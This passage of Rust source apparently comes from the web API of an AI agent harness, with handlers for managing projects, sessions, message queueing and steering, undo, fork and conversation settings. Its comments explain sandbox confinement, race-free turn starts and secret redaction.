    let mut conf = state.config.write().await;
    let existing_defaults = conf
        .projects
        .iter()
        .find(|p| p.id == id)
        .map(|p| p.defaults.clone())
        .unwrap_or_default();
    let mut defaults = payload.defaults.unwrap_or_else(|| existing_defaults.clone());
    // The settings UI echoes a masked webhook back; that means "unchanged",
    // not "store the marker".
    defaults.restore_secrets(&existing_defaults);

    let project = crate::config::Project {
        id: id.clone(),
        name: clean_name.clone(),
        path: path_buf.clone(),
        icon: icon.clone(),
        created_at: chrono::Local::now().to_rfc3339(),
        is_active: set_active,
        defaults: defaults.clone(),
        extra_paths: extra_paths.clone(),
    };

    if let Some(pos) = conf.projects.iter().position(|p| p.id == id) {
        conf.projects[pos] = project.clone();
    } else {
        conf.projects.push(project.clone());
    }

    if set_active {
        conf.active_project_id = id.clone();
        // `sandbox_root` is NOT synced from the project path here. It is the
        // operator's floor (`--sandbox` / the config file) and writing it from a
        // project save is what let a project re-point widen the whole filesystem
        // allowlist. Which project is active is `active_project_id`; the working
        // root of a session is resolved from the project (`resolve_sandbox`).
        for p in &mut conf.projects {
            p.is_active = p.id == id;
        }
    }
    drop(conf);
    state.persist_config().await;
    if let Some(ref db) = state.db {
        let _ = db.upsert_project(&project);
    }

    Ok(Json(ProjectSummary {
        id,
        name: clean_name,
        path: final_path_str,
        icon,
        is_active: set_active,
        session_count: 0,
        defaults: {
            let mut out = defaults;
            out.redact_secrets();
            out
        },
        extra_paths: extra_paths
            .iter()
            .map(|f| f.display().to_string())
            .collect(),
    }))
}

pub async fn set_active_project(
    State(state): State<AppState>,
    Path(id): Path<String>,
) -> Result<Json<ProjectSummary>, (StatusCode, Json<serde_json::Value>)> {
    let mut conf = state.config.write().await;
    let mut target_summary = None;

    if let Some(p) = conf.projects.iter().find(|p| p.id == id).cloned() {
        conf.active_project_id = id.clone();
        // Switching projects must not move the operator's sandbox floor - see
        // `save_project`. The session's own working root comes from the project.
        for proj in &mut conf.projects {
            proj.is_active = proj.id == id;
        }
        target_summary = Some(ProjectSummary {
            id: p.id,
            name: p.name,
            path: p.path.display().to_string(),
            icon: p.icon,
            is_active: true,
            session_count: 0,
            extra_paths: p
                .extra_paths
                .iter()
                .map(|f| f.display().to_string())
                .collect(),
            defaults: {
                let mut defaults = p.defaults;
                defaults.redact_secrets();
                defaults
            },
        });
    }
    drop(conf);
    if target_summary.is_some() {
        state.persist_config().await;
    }

    match target_summary {
        Some(sum) => Ok(Json(sum)),
        // One error shape everywhere: a bare `StatusCode` produced a 404 with NO body,
        // so the UI's `err.error || 'HTTP ' + status` showed nothing but "HTTP 404".
        None => Err(json_api_error(
            StatusCode::NOT_FOUND,
            "Project not found".to_string(),
        )),
    }
}

/// Resolve, validate and canonicalize a list of additional project folders.
///
/// Missing folders are created (matching project creation), relative paths resolve
/// against the process cwd, and the primary project path is never duplicated.
/// Resolve the additional folders of a project, confined to the operator's floor.
///
/// `grandfathered` are the folders this project already holds: they stay granted
/// so an unrelated edit (a rename) does not have to re-justify them.
async fn resolve_extra_paths(
    state: &AppState,
    raw_paths: &[String],
    grandfathered: &[PathBuf],
) -> Result<Vec<std::path::PathBuf>, (StatusCode, Json<serde_json::Value>)> {
    let mut out: Vec<std::path::PathBuf> = Vec::new();
    for raw in raw_paths {
        if raw.trim().is_empty() {
            continue;
        }
        let resolved = resolve_project_folder(state, raw, grandfathered).await?;
        if !out.iter().any(|existing| existing == &resolved) {
            out.push(resolved);
        }
    }
    Ok(out)
}

#[derive(Deserialize)]
pub struct UpdateProjectDefaultsRequest {
    pub name: Option<String>,
    pub icon: Option<String>,
    pub path: Option<String>,
    /// Project model/reasoning/server/orchestrator settings.
    ///
    /// Optional, and omitted means "unchanged". Round-10 QA P2: this used to be a
    /// mandatory whole object, so a client that only wanted to rename a project
    /// (or any script) got a `422 missing field defaults`, and a client that did
    /// send an object had to echo the FULL object or the endpoint silently reset
    /// every setting it left out with a `200 OK`.
    pub defaults: Option<crate::config::ProjectDefaults>,
    /// Additional folders the agent may read/write in this project.
    /// `None` leaves the current list untouched; `Some` replaces it.
    #[serde(default)]
    pub extra_paths: Option<Vec<String>>,
}

pub async fn update_project_defaults(
    State(state): State<AppState>,
    Path(id): Path<String>,
    Json(payload): Json<UpdateProjectDefaultsRequest>,
) -> Result<Json<ProjectSummary>, (StatusCode, Json<serde_json::Value>)> {
    let mut validated_new_path: Option<std::path::PathBuf> = None;
    // The folders this project already owns stay granted (see
    // `ensure_within_operator_floor`), so editing a name never re-justifies a path.
    let grandfathered: Vec<std::path::PathBuf> = {
        let conf = state.config.read().await;
        match conf.projects.iter().find(|p| p.id == id) {
            Some(p) => std::iter::once(p.path.clone())
                .chain(p.extra_paths.iter().cloned())
                .collect(),
            None => Vec::new(),
        }
    };
    if let Some(ref raw_p) = payload.path {
        let trimmed = raw_p.trim();
        if !trimmed.is_empty() {
            validated_new_path =
                Some(resolve_project_folder(&state, trimmed, &grandfathered).await?);
        }
    }

    // Additional folders, when supplied, replace the current list. `None` keeps them.
    let validated_extra_paths = match payload.extra_paths.as_deref() {
        Some(raw) => Some(resolve_extra_paths(&state, raw, &grandfathered).await?),
        None => None,
    };

    let updated = {
        let mut conf = state.config.write().await;
        let mut found_proj = None;
        if let Some(p) = conf.projects.iter_mut().find(|p| p.id == id) {
            if let Some(ref n) = payload.name {
                if !n.trim().is_empty() {
                    p.name = n.trim().to_string();
                }
            }
            if let Some(ref ic) = payload.icon {
                if !ic.trim().is_empty() {
                    p.icon = ic.trim().to_string();
                }
            }
            if let Some(ref np) = validated_new_path {
                p.path = np.clone();
            }
            if let Some(ref extras) = validated_extra_paths {
                // Never list the primary project path twice.
                let primary = p.path.clone();
                p.extra_paths = extras
                    .iter()
                    .filter(|e| e.as_path() != primary.as_path())
                    .cloned()
                    .collect();
            }
            // A supplied `defaults` object replaces the project's settings wholesale (the
            // Settings UI always sends the full object); an omitted one keeps them.
            if let Some(mut d) = payload.defaults {
                // A masked webhook echoed back means "unchanged"; "" clears it.
                d.restore_secrets(&p.defaults);
                p.defaults = d;
            }
            found_proj = Some(p.clone());
        }
        // No `sandbox_root` write here, even for the active project: the floor belongs
    // to the operator (`--sandbox`), and syncing it from a project path was the
    // round-10 CRITICAL C1 widening. A path change is validated against the floor
    // above; the session's working root is resolved from the project itself.
        found_proj
    };
    if let Some(proj) = updated {
        state.persist_config().await;
        if let Some(ref db) = state.db {
            let _ = db.upsert_project(&proj);
        }
        Ok(Json(ProjectSummary {
            id: proj.id,
            name: proj.name,
            path: proj.path.display().to_string(),
            icon: proj.icon,
            is_active: proj.is_active,
            session_count: 0,
            extra_paths: proj
                .extra_paths
                .iter()
                .map(|f| f.display().to_string())
                .collect(),
            defaults: {
                let mut defaults = proj.defaults;
                defaults.redact_secrets();
                defaults
            },
        }))
    } else {
        Err(json_api_error(StatusCode::NOT_FOUND, "Project not found"))
    }
}

pub async fn delete_project(
    State(state): State<AppState>,
    Path(id): Path<String>,
) -> Result<Json<serde_json::Value>, ApiError> {
    let fallback_id = {
        let mut conf = state.config.write().await;
        if conf.projects.len() <= 1 {
            return Err(ApiError::from((StatusCode::BAD_REQUEST, "Cannot delete the only remaining project.".to_string())));
        }

        let orig_len = conf.projects.len();
        conf.projects.retain(|p| p.id != id);

        if conf.projects.len() == orig_len {
            return Err(ApiError::from((StatusCode::NOT_FOUND, "Project not found".to_string())));
        }

        if conf.active_project_id == id {
            if let Some(first) = conf.projects.first() {
                let first_id = first.id.clone();
                conf.active_project_id = first_id;
                // No `sandbox_root` write: deleting a project must not be able to
                // re-point the operator's workspace at the surviving project.
                if let Some(first_mut) = conf.projects.first_mut() {
                    first_mut.is_active = true;
                }
            }
        }

        conf.active_project_id.clone()
    };

    let reassigned_sessions = state.reassign_project_sessions(&id, &fallback_id).await;
    state.persist_config().await;
    if let Some(ref db) = state.db {
        let _ = db.delete_project(&id);
    }

    Ok(Json(serde_json::json!({
        "status": "deleted",
        "id": id,
        "fallback_project_id": fallback_id,
        "reassigned_sessions": reassigned_sessions
    })))
}

pub async fn stop_session(
    State(state): State<AppState>,
    Path(id): Path<String>,
) -> Result<Json<serde_json::Value>, ApiError> {
    if state.stop_session(&id).await {
        Ok(Json(serde_json::json!({ "session_id": id, "status": "stopped" })))
    } else {
        Err(ApiError::from((StatusCode::NOT_FOUND, "Session not found".to_string())))
    }
}

pub async fn compact_session(
    State(state): State<AppState>,
    Path(id): Path<String>,
) -> Result<Json<serde_json::Value>, ApiError> {
    match state.compact_session_memory(&id).await {
        Some((events_compacted, before_tokens, after_tokens, messages_folded)) => {
            // Compaction rewrote history/messages/checkpoints; persist or a restart
            // restores the full uncompacted context.
            state.persist_session_record(&id).await;
            // The engine performs the compaction and then broadcasts the
            // `MemoryCompacted` event through the session's sender DIRECTLY,
            // rather than through `append_session_event`, and it drains the
            // event history it replaces. So a compaction the operator
            // explicitly requests would otherwise be counted nowhere and seen
            // only once, in the stream, by whoever was watching. Record it here
            // with the engine's own reason label.
            record_cost_event(
                &id,
                &HarnessEvent::MemoryCompacted {
                    before_tokens,
                    after_tokens,
                    messages_folded,
                    reason: "manual_compact".to_string(),
                },
            );
            Ok(Json(serde_json::json!({
                "session_id": id,
                "status": "compacted",
                "events_compacted": events_compacted,
                "before_tokens": before_tokens,
                "after_tokens": after_tokens,
                "messages_folded": messages_folded
            })))
        }
        None => Err(ApiError::from((StatusCode::NOT_FOUND, "Session not found".to_string()))),
    }
}

// ============================================================================
// Multi-Turn Messaging, Queue / Steer, Undo, Fork & Rename APIs
// ============================================================================

#[derive(Deserialize)]
pub struct SendMessageRequest {
    #[serde(default)]
    pub content: String,
    #[serde(default)]
    pub attachments: Vec<ChatAttachment>,
    #[serde(default)]
    pub mode: Option<String>,
    pub mock: Option<bool>,
    #[serde(default)]
    pub slash_command: Option<String>,
    #[serde(default)]
    pub slash_args: Option<String>,
}

pub async fn send_session_message(
    State(state): State<AppState>,
    Path(id): Path<String>,
    headers: axum::http::HeaderMap,
    attached: Option<axum::Extension<crate::accounts::Principal>>,
    Json(payload): Json<SendMessageRequest>,
) -> Result<Json<serde_json::Value>, ApiError> {
    // Read before the `state` move below - `turn_account_id` borrows it.
    let turn_account = turn_account_id(&state, &headers, attached.as_ref().map(|e| &e.0));
    let mode = payload
        .mode
        .as_deref()
        .unwrap_or("queue")
        .trim()
        .to_ascii_lowercase();
    if mode != "queue" && mode != "steer" {
        return Err(ApiError::from((            StatusCode::BAD_REQUEST,
            format!("Invalid mode '{}': expected 'queue' or 'steer'", mode),)));
    }

    if !state.ensure_session_loaded(&id).await {
        return Err(ApiError::from((StatusCode::NOT_FOUND, "Session not found".to_string())));
    }

    let conf = { state.config.read().await.clone() };
    let sandbox = state.resolve_session_sandbox(&id).await;
    let (prompt, slash_cmd, slash_args) = resolve_slash_input(
        &conf,
        &sandbox,
        &payload.content,
        payload.slash_command.as_deref(),
        payload.slash_args.as_deref(),
    );

    if prompt.is_empty() && slash_cmd.is_none() && payload.attachments.is_empty() {
        return Err(ApiError::from((            StatusCode::BAD_REQUEST,
            "Message content, attachments, or slash command cannot be empty".to_string(),)));
    }

    // The same application cap `create_session` enforces. The transport limit is
    // 32MB for attachments, so without this a multi-megabyte prompt was stored,
    // sent to the model, and failed there as a raw context-length error - while
    // staying in the DB forever.
    let prompt_len = prompt.chars().count();
    if prompt_len > MAX_TASK_CHARS {
        return Err(ApiError::from((
            StatusCode::PAYLOAD_TOO_LARGE,
            format!(
                "Prompt is too large: {prompt_len} characters (limit {MAX_TASK_CHARS}). \
                 Split it into smaller tasks or attach a file."
            ),
        )));
    }

    let use_mock = payload.mock.unwrap_or(conf.mock_mode);

    // The `/goal` write happens BEFORE the gate, and only here.
    //
    // It used to happen twice: once inside `resolve_turn_preamble`, which runs
    // before the gate and with NO ownership check, and once here. A non-owner's
    // `/goal complete` on a BUSY session cleared the owner's goal and re-stamped
    // it to the caller inside that preamble, so by the time the gate refused the
    // turn there was nothing left for the check below to protect. The preamble is
    // now read-only and this block is the only writer, so the ownership check is
    // the last word on it.
    //
    // It also has to run before the gate rather than after it: the slash
    // directive and the standing-goal banner are both built from the config
    // INSIDE the gate, so a goal written after it would reach every LATER turn
    // and miss the very turn that asked for it - the goal would be stored and
    // invisible until the next message.
    if slash_cmd.as_deref() == Some("goal") {
        let args_str = slash_args.as_deref().unwrap_or("");
        if !args_str.trim().is_empty() {
            let mutation = {
                let mut live = state.config.write().await;
                crate::state::apply_goal_directive(&mut live, &id, args_str)
            };
            if mutation != crate::state::GoalMutation::Unchanged {
                state.bump_config_revision().await;
                state.persist_config().await;
            }
        }
    }

    // The turn start is ONE atomic gate, not a read followed by a write.
    //
    // This used to read `status == "running"` here, under a READ lock that it
    // released immediately, and only then (after the steer/queue split) take the
    // WRITE lock to install a fresh `cancel_notify` and begin the turn. Two
    // requests that arrived in that window - a double-clicked Send, two tabs, an
    // auto-continue retry landing on a manual send - both saw "not running" and
    // both began turns. The second `reset_cancel_notify` orphaned the first
    // runner's cancel handle, so Stop signalled a `Notify` that nobody was
    // parked on while the first turn kept executing tools, and the two turns
    // interleaved their history.
    //
    // The gate answers Started/AlreadyRunning/NotFound from inside ONE write
    // lock that also does the `cancel_notify` swap, so a turn starts exactly
    // once per session and the winner's token is the one Stop reaches. Only when
    // the gate reports AlreadyRunning do we take the steer/queue path - a steer
    // still steers the turn that is actually running.
    let started = state
        .begin_turn_exclusive(
            &id,
            &prompt,
            payload.attachments.clone(),
            slash_cmd.as_deref(),
            slash_args.as_deref(),
            None,
        )
        .await;

    let (turn_id, prior_messages, steer_inbox, event_tx, cancel_notify, project_id) = match started {
        crate::state::TurnStart::Started {
            turn_id,
            prior_messages,
            steer_inbox,
            event_tx,
            cancel_notify,
            project_id,
        } => (
            turn_id,
            prior_messages,
            steer_inbox,
            event_tx,
            cancel_notify,
            project_id,
        ),
        crate::state::TurnStart::NotFound => {
            return Err(ApiError::from((StatusCode::NOT_FOUND, "Session not found".to_string())));
        }
        crate::state::TurnStart::AlreadyRunning => {
            // Turn already running: steer steers the live turn, anything else
            // queues behind it. Both are the pre-existing behaviours; what is new
            // is that they now happen with certainty about WHO is running.
            if mode == "steer" {
            let base_steer = if let Some(ref cmd) = slash_cmd {
                let args_str = slash_args.as_deref().unwrap_or("");
                // The goal was already applied by the shared block above, before
                // the running/not-running split, so the directive is built from
                // the config as it now stands rather than from what the operator
                // typed. That is what makes a `/goal` on an idle turn report the
                // goal it just set instead of "No goal is set".
                let latest_conf = state.config.read().await.clone();
                let (_, _, directive) = crate::state::build_slash_command_directive(
                    &latest_conf,
                    &sandbox,
                    cmd,
                    args_str,
                );
                if prompt.is_empty() {
                    directive
                } else {
                    format!("{}\n\n{}", directive, prompt)
                }
            } else {
                prompt.clone()
            };
            let att_text = format_attachments_as_text(&payload.attachments, true);
            let steer_text = if att_text.is_empty() {
                base_steer
            } else if base_steer.is_empty() {
                att_text
            } else {
                format!("{}\n\n{}", base_steer, att_text)
            };
            let remote_run = { state.active_remote_runs.read().await.get(&id).cloned() };
            if let Some((remote_srv, remote_run_id)) = remote_run {
                crate::remote::forward_remote_steer(&remote_srv, &remote_run_id, &steer_text)
                    .await
                    .map_err(|e| (StatusCode::BAD_GATEWAY, e))?;
            } else if !state.push_steer(&id, steer_text.clone()).await {
                return Err(ApiError::from((StatusCode::NOT_FOUND, "Session not found".to_string())));
            }
            return Ok(Json(serde_json::json!({
                "status": "steered",
                "content": steer_text
            })));
        }

        let (item, position, queue) = state
            .enqueue_prompt_with_command_and_attachments(
                &id,
                prompt,
                payload.attachments,
                slash_cmd,
                slash_args,
            )
            .await
            .ok_or((StatusCode::NOT_FOUND, "Session not found".to_string()))?;

        let display_content = format_session_title_with_attachments(
            &item.content,
            &item.attachments,
            item.slash_command.as_deref(),
            item.slash_args.as_deref(),
        );
        state
            .emit_session_event(
                &id,
                HarnessEvent::PromptQueued {
                    queue_id: item.id.clone(),
                    content: display_content,
                    position,
                },
            )
            .await;
        state
            .emit_session_event(
                &id,
                HarnessEvent::QueueUpdated {
                    queue: queue_to_json_values(&queue),
                },
            )
            .await;

        // Guard against the active turn completing right before enqueue_prompt acquired the write lock
        let status_now = {
            let lock = state.sessions.read().await;
            lock.get(&id).map(|s| s.status.clone())
        };
        // EVERY terminal status drains, not only "completed". `completed` was the
        // one this re-checked, on the theory that a successful turn was the only
        // thing a queued prompt could be waiting behind. A turn that ends
        // `failed`, `error`, `panic` or `stopped` leaves the session just as idle
        // - the runner has already broken out of its loop - so a prompt enqueued
        // into that window sat behind a `200 {"status":"queued"}` until some
        // later turn happened to begin, which is the silent drop this route
        // exists to prevent.
        let turn_is_over = matches!(
            status_now.as_deref(),
            Some("completed" | "failed" | "error" | "stopped" | "panic")
        );
        if turn_is_over {
            if let Some((popped, remaining)) = state.pop_queued_prompt(&id).await {
                // No live runner here (the turn finished), so this is a FRESH
                // turn-start and the gate installs its own cancel token. If a
                // request that arrived while this one was enqueueing already
                // started a turn, the gate refuses and the prompt goes back to
                // the front of the queue rather than being dropped.
                if let Some((
                    next_task,
                    next_attachments,
                    prior_messages,
                    steer_inbox,
                    next_tx,
                    next_notify,
                    next_project,
                )) = prepare_queued_turn(&state, &id, &popped, &remaining, None).await
                {
                        spawn_session_turn(
                            state,
                            id,
                            next_task,
                            next_attachments,
                            next_project,
                            prior_messages,
                            steer_inbox,
                            next_tx,
                            next_notify,
                            use_mock,
                            turn_account,
                        );
                    } else {
                        let _ = state.requeue_prompt_front(&id, popped).await;
                    }
                }
            }
            return Ok(Json(serde_json::json!({
                "status": "queued",
                "queue_id": item.id,
                "position": position,
                "queue": queue
            })));
        }
    };

    // Started: this request owns the session's runner, and it holds the gate's
    // fresh `cancel_notify`, so Stop reaches it.
    let mut runner_task = format_runner_task(&prompt, slash_cmd.as_deref(), slash_args.as_deref());
    if runner_task.trim().is_empty() && !payload.attachments.is_empty() {
        runner_task = "Analyze the attached file(s).".to_string();
    }
    let should_retitle = {
        let lock = state.sessions.read().await;
        lock.get(&id).is_some_and(|s| s.task == "New Conversation")
    };
    if should_retitle {
        let new_title = format_session_title_with_attachments(
            &prompt,
            &payload.attachments,
            slash_cmd.as_deref(),
            slash_args.as_deref(),
        );
        state.rename_session(&id, new_title).await;
    }
    spawn_session_turn(
        state,
        id,
        runner_task,
        payload.attachments,
        project_id,
        prior_messages,
        steer_inbox,
        event_tx,
        cancel_notify,
        use_mock,
        turn_account,
    );

    Ok(Json(serde_json::json!({
        "status": "running",
        "turn_id": turn_id
    })))
}

/// `POST /api/sessions/:id/continue` - resume a turn that ended abnormally.
///
/// The requirement this implements: "clicking it regenerates the turn and keeps
/// continuing without adding anything additional to the message history". So:
/// no `UserMessage` is recorded, nothing is appended to the visible transcript
/// except a labelled directive, and the loop resumes from the same `llm_messages`
/// the failed turn left behind. It is the `/continue` slash directive driven
/// with an empty prompt, which `begin_turn_*` treats as command-only.
pub async fn continue_session_turn(
    State(state): State<AppState>,
    Path(id): Path<String>,
    headers: axum::http::HeaderMap,
    attached: Option<axum::Extension<crate::accounts::Principal>>,
) -> Result<Json<serde_json::Value>, ApiError> {
    if !state.ensure_session_loaded(&id).await {
        return Err(ApiError::from((StatusCode::NOT_FOUND, "Session not found".to_string())));
    }

    let is_running = {
        let lock = state.sessions.read().await;
        lock.get(&id).map(|s| s.status == "running").unwrap_or(false)
    };
    if is_running {
        return Err(ApiError::from((            StatusCode::CONFLICT,
            "That session is already running - wait for the current turn to finish.".to_string(),)));
    }

    let conf = { state.config.read().await.clone() };
    let use_mock = conf.mock_mode;
    // Read before the `state` move below - `turn_account_id` borrows it.
    let turn_account = turn_account_id(&state, &headers, attached.as_ref().map(|e| &e.0));

    // Empty prompt + a command => command-only: a SystemCommand directive, no
    // UserMessage, and a TurnCheckpoint whose prompt is the directive itself.
    // Through the gate, so a Continue that lands beside a turn that just started
    // is the same 409 as before instead of a second runner.
    let (turn_id, prior_messages, steer_inbox, event_tx, cancel_notify, project_id) =
        match state
            .begin_turn_exclusive(&id, "", Vec::new(), Some("continue"), None, None)
            .await
        {
            crate::state::TurnStart::Started {
                turn_id,
                prior_messages,
                steer_inbox,
                event_tx,
                cancel_notify,
                project_id,
            } => (
                turn_id,
                prior_messages,
                steer_inbox,
                event_tx,
                cancel_notify,
                project_id,
            ),
            crate::state::TurnStart::AlreadyRunning => {
                return Err(ApiError::from((StatusCode::CONFLICT,
                    "That session is already running - wait for the current turn to finish.".to_string(),)));
            }
            crate::state::TurnStart::NotFound => {
                return Err(ApiError::from((StatusCode::NOT_FOUND, "Session not found".to_string())));
            }
        };

    spawn_session_turn(
        state,
        id,
        "Continue the interrupted turn.".to_string(),
        Vec::new(),
        project_id,
        prior_messages,
        steer_inbox,
        event_tx,
        cancel_notify,
        use_mock,
        turn_account,
    );

    Ok(Json(serde_json::json!({
        "status": "running",
        "turn_id": turn_id
    })))
}

pub async fn get_session_queue(
    State(state): State<AppState>,
    Path(id): Path<String>,
) -> Result<Json<serde_json::Value>, ApiError> {
    let queue = state
        .list_queued_prompts(&id)
        .await
        .ok_or((StatusCode::NOT_FOUND, "Session not found".to_string()))?;
    Ok(Json(serde_json::json!({ "queue": queue })))
}

pub async fn delete_queued_prompt(
    State(state): State<AppState>,
    Path((id, queue_id)): Path<(String, String)>,
) -> Result<Json<serde_json::Value>, ApiError> {
    let queue = state
        .remove_queued_prompt(&id, &queue_id)
        .await
        .ok_or((StatusCode::NOT_FOUND, "Session or queued prompt not found".to_string()))?;

    state
        .emit_session_event(
            &id,
            HarnessEvent::QueueUpdated {
                queue: queue_to_json_values(&queue),
            },
        )
        .await;

    Ok(Json(serde_json::json!({
        "status": "removed",
        "queue": queue
    })))
}

pub async fn steer_queued_prompt(
    State(state): State<AppState>,
    Path((id, queue_id)): Path<(String, String)>,
) -> Result<Json<serde_json::Value>, ApiError> {
    let (item, queue) = state
        .promote_queued_to_steer(&id, &queue_id)
        .await
        .ok_or((StatusCode::NOT_FOUND, "Session or queued prompt not found".to_string()))?;

    state
        .emit_session_event(
            &id,
            HarnessEvent::QueueUpdated {
                queue: queue_to_json_values(&queue),
            },
        )
        .await;

    Ok(Json(serde_json::json!({
        "status": "steered",
        "queue_id": item.id,
        "content": item.content,
        "queue": queue
    })))
}

#[derive(Deserialize)]
pub struct UndoSessionRequest {
    pub turn_id: usize,
}

pub async fn undo_session_turn(
    State(state): State<AppState>,
    Path(id): Path<String>,
    Json(payload): Json<UndoSessionRequest>,
) -> Result<Json<serde_json::Value>, ApiError> {
    let _ = state.ensure_session_loaded(&id).await;
    let (restored_prompt, history) = state
        .undo_to_turn(&id, payload.turn_id)
        .await
        .ok_or((
            StatusCode::NOT_FOUND,
            format!("Session '{}' or turn {} not found", id, payload.turn_id),
        ))?;
    state.persist_session_record(&id).await;

    Ok(Json(serde_json::json!({
        "status": "undone",
        "session_id": id,
        "restored_prompt": restored_prompt,
        "history": history
    })))
}

#[derive(Deserialize, Default)]
pub struct ForkSessionRequest {
    pub turn_id: Option<usize>,
}

pub async fn fork_session(
    State(state): State<AppState>,
    Path(id): Path<String>,
    body: Bytes,
) -> Result<Json<serde_json::Value>, ApiError> {
    let _ = state.ensure_session_loaded(&id).await;
    let payload: ForkSessionRequest = if body.is_empty() {
        ForkSessionRequest::default()
    } else {
        serde_json::from_slice(&body)
            .map_err(|e| (StatusCode::BAD_REQUEST, format!("Invalid JSON body: {}", e)))?
    };

    let (new_session_id, title, project_id) = state
        .fork_session(&id, payload.turn_id)
        .await
        .ok_or((
            StatusCode::NOT_FOUND,
            format!("Session '{}' or turn {:?} not found", id, payload.turn_id),
        ))?;

    Ok(Json(serde_json::json!({
        "session_id": new_session_id,
        "title": title,
        "project_id": project_id
    })))
}

#[derive(Deserialize)]
pub struct RenameSessionRequest {
    pub title: String,
}

pub async fn rename_session(
    State(state): State<AppState>,
    Path(id): Path<String>,
    Json(payload): Json<RenameSessionRequest>,
) -> Result<Json<serde_json::Value>, ApiError> {
    let title = payload.title.trim().to_string();
    if title.is_empty() {
        return Err(ApiError::from((StatusCode::BAD_REQUEST, "Title cannot be empty".to_string())));
    }

    if state.rename_session(&id, title.clone()).await {
        Ok(Json(serde_json::json!({
            "status": "renamed",
            "id": id,
            "title": title
        })))
    } else {
        Err(ApiError::from((
                StatusCode::NOT_FOUND,
                format!("Session '{}' not found", id),
            )))
    }
}

#[derive(Deserialize, Default)]
pub struct CreateIdleConversationRequest {
    pub title: Option<String>,
    pub project_id: Option<String>,
    pub server_id: Option<String>,
    pub orchestrator_mode: Option<bool>,
    pub model: Option<String>,
    pub provider_id: Option<String>,
    pub reasoning_effort: Option<String>,
}

pub async fn create_idle_conversation(
    State(state): State<AppState>,
    headers: axum::http::HeaderMap,
    attached: Option<axum::Extension<crate::accounts::Principal>>,
    Json(payload): Json<CreateIdleConversationRequest>,
) -> Result<Json<SessionSummary>, ApiError> {
    // Unique per allocation: concurrent creators must not share a millisecond id.
    let session_id = crate::state::unique_session_id(&state).await;
    let title = payload
        .title
        .map(|s| s.trim().to_string())
        .filter(|s| !s.is_empty())
        .unwrap_or_else(|| "New Conversation".to_string());
    // Fall back to the active project so project defaults still apply.
    let project_id = payload
        .project_id
        .map(|p| p.trim().to_string())
        .filter(|p| !p.is_empty())
        .unwrap_or_else(|| {
            state
                .config
                .try_read()
                .map(|c| c.active_project_id.clone())
                .unwrap_or_default()
        });

    let _ = state
        .create_session_with_options(
            session_id.clone(),
            title,
            project_id,
            payload.server_id,
            payload.orchestrator_mode,
            // An empty model means "use the project default", not an override.
            payload
                .model
                .map(|m| m.trim().to_string())
                .filter(|m| !m.is_empty()),
            "idle",
        )
        .await;
    // The resolved server, not the payload field: an omitted id falls back to
    // the project default and then the active server (see
    // `create_session_with_options`), and every one of those is a server the
    // account must be scoped to use.
    let resolved_server = {
        let lock = state.sessions.read().await;
        lock.get(&session_id)
            .map(|s| s.server_id.clone())
            .unwrap_or_default()
    };
    if let Err(e) = require_server_scope(
        &current_principal(&state, &headers, attached.as_ref().map(|e| &e.0)),
        &resolved_server,
    ) {
        state.delete_session(&session_id).await;
        return Err(e);
    }
    if payload
        .provider_id
        .as_deref()
        .map(|p| !p.trim().is_empty())
        .unwrap_or(false)
        || payload
            .reasoning_effort
            .as_deref()
            .map(|e| !e.trim().is_empty())
            .unwrap_or(false)
    {
        state
            .update_session_meta(
                &session_id,
                None,
                None,
                None,
                None,
                None,
                payload.provider_id,
                payload.reasoning_effort,
                None,
            )
            .await;
    }

    let lock = state.sessions.read().await;
    // The session can be deleted by another request between the insert above
    // and this read; that is a 409, not a panic that kills the connection.
    let Some(s) = lock.get(&session_id) else {
        return Err(ApiError::from((
            StatusCode::CONFLICT,
            "The conversation was removed while it was being created.".to_string(),
        )));
    };
    Ok(Json(SessionSummary {
        id: s.id.clone(),
        project_id: s.project_id.clone(),
        created_at: s.created_at.clone(),
        updated_at: s.updated_at.clone(),
        task: s.task.clone(),
        status: s.status.clone(),
        model: s.model.clone(),
        provider_id: s.provider_id.clone(),
        reasoning_effort: s.reasoning_effort.clone(),
        server_id: s.server_id.clone(),
        orchestrator_mode: s.orchestrator_mode,
        modify_mode: s.modify_mode,
        discord_webhook_url: redacted_webhook(&s.discord_webhook_url),
        knowledge_only: crate::config::is_knowledge_only_project(&s.project_id),
    }))
}

#[derive(Deserialize, Default)]
pub struct UpdateSessionMetaRequest {
    pub title: Option<String>,
    pub project_id: Option<String>,
    pub server_id: Option<String>,
    pub orchestrator_mode: Option<bool>,
    pub model: Option<String>,
    pub provider_id: Option<String>,
    pub reasoning_effort: Option<String>,
    /// Per-conversation Discord webhook. The marker means "unchanged"; `""`
    /// clears the override so the conversation inherits project/global again.
    pub discord_webhook_url: Option<String>,
}

pub async fn update_session_meta_handler(
    State(state): State<AppState>,
    Path(id): Path<String>,
    headers: axum::http::HeaderMap,
    attached: Option<axum::Extension<crate::accounts::Principal>>,
    Json(payload): Json<UpdateSessionMetaRequest>,
) -> Result<Json<serde_json::Value>, ApiError> {
    if !state.ensure_session_loaded(&id).await {
        return Err(ApiError::from((StatusCode::NOT_FOUND, format!("Session '{}' not found", id))));
    }
    // Re-pointing a conversation at another server is the same selection as
    // creating it there, so it passes the same scope gate.
    if let Some(server_id) = payload.server_id.as_deref().map(str::trim).filter(|s| !s.is_empty()) {
        require_server_scope(
            &current_principal(&state, &headers, attached.as_ref().map(|e| &e.0)),
            server_id,
        )?;
    }
    if let Some(ref t) = payload.title {
        if t.trim().is_empty() {
            return Err(ApiError::from((StatusCode::BAD_REQUEST, "Title cannot be empty".to_string())));
        }
    }
    let title_opt = payload.title.map(|s| s.trim().to_string());
    let is_rename_only = title_opt.is_some()
        && payload.project_id.is_none()
        && payload.server_id.is_none()
        && payload.orchestrator_mode.is_none()
        && payload.model.is_none()
        && payload.provider_id.is_none()
        && payload.reasoning_effort.is_none()
        && payload.discord_webhook_url.is_none();
    if state
        .update_session_meta(
            &id,
            title_opt.clone(),
            payload.project_id.clone(),
            payload.server_id.clone(),
            payload.orchestrator_mode,
            payload.model.clone(),
            payload.provider_id.clone(),
            payload.reasoning_effort.clone(),
            payload.discord_webhook_url.clone(),
        )
        .await
    {
        // The stored value, answered redacted - never the URL the client sent.
        let webhook = {
            let lock = state.sessions.read().await;
            lock.get(&id)
                .map(|s| redacted_webhook(&s.discord_webhook_url))
                .unwrap_or_default()
        };
        Ok(Json(serde_json::json!({
            "status": if is_rename_only { "renamed" } else { "updated" },
            "id": id,
            "title": title_opt,
            "project_id": payload.project_id,
            "server_id": payload.server_id,
            "orchestrator_mode": payload.orchestrator_mode,
            "model": payload.model,
            "provider_id": payload.provider_id,
            "reasoning_effort": payload.reasoning_effort,
            "discord_webhook_url": webhook
        })))
    } else {
